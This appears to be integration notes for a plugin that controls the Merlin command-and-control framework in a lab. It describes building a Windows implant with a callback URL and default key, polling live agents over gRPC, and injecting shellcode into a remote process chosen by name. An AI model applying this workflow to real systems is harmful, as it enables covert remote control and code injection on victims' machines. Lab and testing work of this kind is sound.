# Merlin integration notes

Tested against the Merlin server `v1.2.1` (build
`13e717501eb642a5facc0f89330fc071571d290a`) and merlin-agent `v2.5.1`.

## Agent build

The agent Makefile injects all configuration at link time via `-ldflags -X`:

```text
make windows PROTO=h2c URL=http://192.168.88.13:8443/ PSK=notmerlin
```

Relevant Makefile variables:

| Variable | Ldflag | Default |
| --- | --- | --- |
| `PROTO` | `main.protocol` | `h2` |
| `URL` | `main.url` | `https://127.0.0.1:443` |
| `PSK` | `main.psk` | `merlin` |
| `SLEEP` | `main.sleep` | `30s` |
| `SKEW` | `main.skew` | `3000` |
| `PAD` | `main.padding` | `4096` |
| `SECURE` | `main.secure` | `false` |
| `AUTH` | `main.auth` | `opaque` |
| `TRANSFORMS` | `main.transforms` | `jwe,gob-base` |
| `HTTPCLIENT` | `main.httpClient` | `go` |
| `TAGS` | Go build tags | empty |
| `USERAGENT` | `main.useragent` | Chrome 40 UA |
| `PROXY`, `KILLDATE`, `RETRY` | `main.proxy` etc. | empty / `0` / `7` |

Output directory is computed by the Makefile:

```text
VERSION=$(shell cat ./core/core.go |grep "var Version ="|cut -d"\"" -f2)
BUILD=$(shell git rev-parse HEAD)
DIR=bin/v${VERSION}/${BUILD}
```

so the Windows executable is written to
`bin/v<version>/<git-HEAD-sha>/merlinAgent-Windows-x64.exe`.
`plugin/merlin/agent_compile.py` computes the same path from
`core/core.go` + `git rev-parse HEAD`, runs `make`, and copies the result to
its stable `--out` path. If the expected file is missing it falls back to the
newest matching file under `bin/v*/**`.

`bin/` is listed in merlin-agent's `.gitignore`, so the built agent and the
helper output do not pollute candidate commits.

## Callback detection over gRPC

Merlin's server exposes a gRPC service (`rpc.Merlin`) on `127.0.0.1:50051`
(used by `merlinCLI`). Every unary and stream RPC is guarded by an interceptor
that requires the password in the `authorization` gRPC metadata key (default
`merlin`). The server always serves TLS with a generated self-signed
certificate; `merlinCLI -secure` is off by default, matching
`verify_tls: false` in the plugin config.

The plugin uses one unary RPC:

```proto
rpc GetAgentRows(google.protobuf.Empty) returns (TableData) {}

message TableRows { repeated string row = 1; }
message TableData {
  repeated string header = 1;
  repeated TableRows rows = 2;
}
```

`GetAgentRows` returns only alive agents with the same table `merlinCLI`
displays for `sessions`:

```text
Agent GUID | Transport | Platform | Host | User | Process | Status | Last Checkin | Note
```

The plugin maps those headers to `id`, `transport`, `platform`, `host`,
`user`, `process`, `status`, `last_checkin`, `note` and adds
`kind: "agent"`. The agent UUID is used for snapshot/new-callback detection.

### Libraries used

`callback.py` uses third-party libraries (listed in `requirements.txt`) for
the protocol stack instead of implementing it from scratch:

1. `grpclib` provides the authenticated TLS gRPC client, including HTTP/2
   framing and flow control via its `h2` dependency.
2. `hpack` (used under `grpclib`/`h2`) handles HPACK header compression.
3. `protobuf` serializes and parses the generated `merlin_rpc_pb2` messages
   (`TableData`, `ID`, `AgentCMD`, `Job`, `Jobs`, `Message`) from
   `merlin_rpc.proto`.
4. `shlex` from the Python standard library tokenizes Merlin CLI-style
   scenario commands while preserving Windows backslashes (`posix=True` with
   escapes disabled).

Each RPC passes the operator password in the `authorization` gRPC metadata key
and connects with ALPN `h2`, skipping certificate verification unless
`verify_tls` is enabled. The server-side `Listen` stream is read with a
`quiet_timeout_s` idle cutoff after the first message or an overall `timeout_s`
deadline.

## Process lookup and shellcode injection

`execute-shellcode remote <pid|process-name> <shellcode>` sends an `AgentCMD`
request to `rpc.Merlin/ExecuteShellcode` with arguments
`[<base64 shellcode>, "remote", <pid>]` (or `"rtlcreateuserthread"` /
`"userapc"`). When the target is a process name instead of a numeric PID, the
plugin first calls `rpc.Merlin/PS` with an `rpc.ID` request containing the agent
GUID. The agent's `ps` job returns a tab-separated table:

```text
PID	PPID	ARCH	OWNER	EXE
6164	5460	x64	LAB\user	StartMenuExperienceHost.exe
```

The plugin picks the exact process name (case-insensitive), preferring an x64
entry, and uses its PID for the `ExecuteShellcode` request. The agent reports
success as the job stdout `Shellcode remote method successfully executed`; a
non-empty agent stderr is returned as a failed job.
